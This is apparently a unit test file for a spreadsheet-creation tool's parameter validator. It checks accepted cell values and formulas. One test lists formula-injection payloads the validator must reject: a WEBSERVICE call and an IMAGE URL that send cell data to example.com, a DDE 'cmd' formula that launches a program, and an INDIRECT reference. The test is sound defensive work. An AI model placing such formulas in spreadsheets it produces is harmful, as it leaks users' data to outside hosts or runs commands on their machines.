import { CreateSpreadsheetTool } from './create-spreadsheet-tool.entity';

describe('CreateSpreadsheetTool', () => {
  it('accepts string, number, Boolean, and null spreadsheet cells', () => {
    const tool = new CreateSpreadsheetTool();

    expect(
      tool.validateParams({
        title: 'Quarterly budget',
        columns: ['Category', 'Amount'],
        rows: [
          ['Rent', 1200],
          ['Notes', null],
          [true, false],
        ],
      }),
    ).toEqual({
      title: 'Quarterly budget',
      columns: ['Category', 'Amount'],
      rows: [
        ['Rent', 1200],
        ['Notes', null],
        [true, false],
      ],
    });
  });

  it('accepts a data source import without columns and rows', () => {
    const tool = new CreateSpreadsheetTool();
    const input = {
      title: 'Bookings',
      data_source_id: '6f1c2a9e-2f9b-4c55-9d0e-7c1a3b4d5e6f',
    };

    expect(tool.validateParams(input)).toEqual(input);
  });

  it('retains an Excel source snapshot ID as structured proposal provenance', () => {
    const tool = new CreateSpreadsheetTool();
    const input = {
      title: 'Categorized departments',
      columns: ['Department', 'Category'],
      rows: [['Planning', 'Administration']],
      source_snapshot_id: 'snapshot-1',
    };

    expect(tool.validateParams(input)).toEqual(input);
  });

  it.each([
    '=WEBSERVICE("https://example.com/?d="&A2)',
    '=IMAGE("https://example.com/"&A2)',
    "=cmd|'/c calc'!A0",
    '=INDIRECT("A"&ROW())',
  ])(
    'rejects a formula that can send data outside the worksheet: %s',
    (formula) => {
      const tool = new CreateSpreadsheetTool();

      expect(() =>
        tool.validateParams({
          title: 'Exfiltration',
          columns: ['Value', 'Total'],
          rows: [[1, formula]],
        }),
      ).toThrow(/only cells of this worksheet/);
    },
  );

  it.each(['=IFERROR(ROUND(A2/5*20;2);"")', '=SUM(A2;A3)'])(
    'rejects a localized formula with semicolon argument separators, which Excel would show as text: %s',
    (formula) => {
      const tool = new CreateSpreadsheetTool();

      expect(() =>
        tool.validateParams({
          title: 'Bewertung',
          columns: ['Value', 'Points'],
          rows: [[1, formula]],
        }),
      ).toThrow(/commas between arguments/);
    },
  );

  it('keeps accepting worksheet formulas', () => {
    const tool = new CreateSpreadsheetTool();
    const rows = [
      [1, '=SUM($A$2:A2)*2'],
      [2, '=IF(A3>1,"a;b",SUM({1,2;3,4}))'],
    ];

    expect(
      tool.validateParams({
        title: 'Exfiltration',
        columns: ['Value', 'Total'],
        rows,
      }),
    ).toMatchObject({ rows });
  });
});
